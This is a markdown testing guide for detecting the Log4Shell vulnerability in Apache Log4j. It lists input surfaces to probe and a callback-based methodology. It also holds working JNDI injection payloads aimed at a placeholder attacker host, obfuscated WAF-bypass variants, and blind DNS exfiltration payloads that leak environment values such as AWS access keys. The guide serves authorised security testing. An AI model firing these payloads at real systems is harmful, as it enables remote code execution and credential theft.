# Log4Shell (CVE-2021-44228) Detection

## Overview

Critical RCE in Apache Log4j 2.x (< 2.15.0). Log4j evaluates `${jndi:ldap://attacker/payload}` within logged messages, triggering outbound lookup → RCE. Key challenge: identifying every place user input reaches a log statement.

## Identifying Log4j Usage

**Direct indicators:**
- Stack traces with `org.apache.logging.log4j`, `log4j2.xml`, `Log4jLogger`
- Maven/Gradle deps: `log4j-core`, `log4j-api`
- Response headers revealing Java app servers (Tomcat, JBoss, WebLogic, WildFly)

**Indirect indicators:**
- Any Java app (`.jar`, `.war`, `.ear`) — Log4j is ubiquitous
- Spring Boot, Apache Struts, Solr, VMware products, Elasticsearch (pre-8.x)

## Input Surfaces to Test

| Input Surface | Injection Point | Often Overlooked |
|--------------|----------------|-----------------|
| HTTP Headers | `User-Agent`, `Referer`, `X-Forwarded-For`, `Accept-Language` | No |
| Form parameters | Login username, search, comment | No |
| JSON values | Any string field in JSON body | Yes |
| XML elements | Text nodes in XML/SOAP body | Yes |
| GraphQL arguments | Query variables, operation names | Yes |
| WebSocket messages | Any text field | Yes |
| File upload filenames | `filename` in `Content-Disposition` | Yes |
| URL path segments | `/api/${jndi:...}/resource` | Yes |
| Query parameter names | `?${jndi:...}=value` | Yes |
| Cookie values | `Cookie: session=${jndi:...}` | Sometimes |
| OAuth parameters | `client_id`, `redirect_uri`, `state` | Yes |

## Detection Payloads

### Basic

```
${jndi:dns://UNIQUE_ID.attacker.example.com}
${jndi:ldap://UNIQUE_ID.attacker.example.com/a}
```

Use unique ID per injection point to correlate callbacks.

### WAF Bypass Patterns

```
${${lower:j}ndi:${lower:l}dap://attacker.example.com/a}
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.example.com/a}
${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//attacker.example.com/a}
${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://attacker.example.com/a}
${${upper:j}${upper:n}${upper:d}${upper:i}:ldap://attacker.example.com/a}
${j${${:-l}${:-o}${:-w}${:-e}${:-r}:n}di:ldap://attacker.example.com/a}
```

### Env Variable Exfiltration (Blind)

```
${jndi:dns://${env:AWS_ACCESS_KEY_ID}.attacker.example.com}
${jndi:dns://${env:HOSTNAME}.attacker.example.com}
${jndi:dns://${sys:java.version}.attacker.example.com}
${jndi:dns://${env:USER}.attacker.example.com}
```

## Testing Methodology

1. Set up DNS callback (Caido OAST, Interactsh, custom DNS)
2. Generate unique callback subdomain per injection point
3. Inject basic payload across all surfaces
4. Monitor callbacks; correlate by unique ID
5. If no callback, retry with WAF bypass patterns
6. Test delayed logging — some inputs logged async; wait 24h before concluding no vuln
7. Confirm version via `${jndi:dns://${sys:java.version}.attacker.example.com}`

## Key Takeaways

- Log4Shell affects any string processed by Log4j — testing headers only is insufficient
- JSON, XML, GraphQL, WebSocket, file upload filenames are commonly missed
- WAF bypass patterns using nested expression evaluation bypass pattern-matching WAFs
- Use unique callback IDs per surface to identify exact injection point
- Async logging means callbacks may be delayed — monitor 24h+
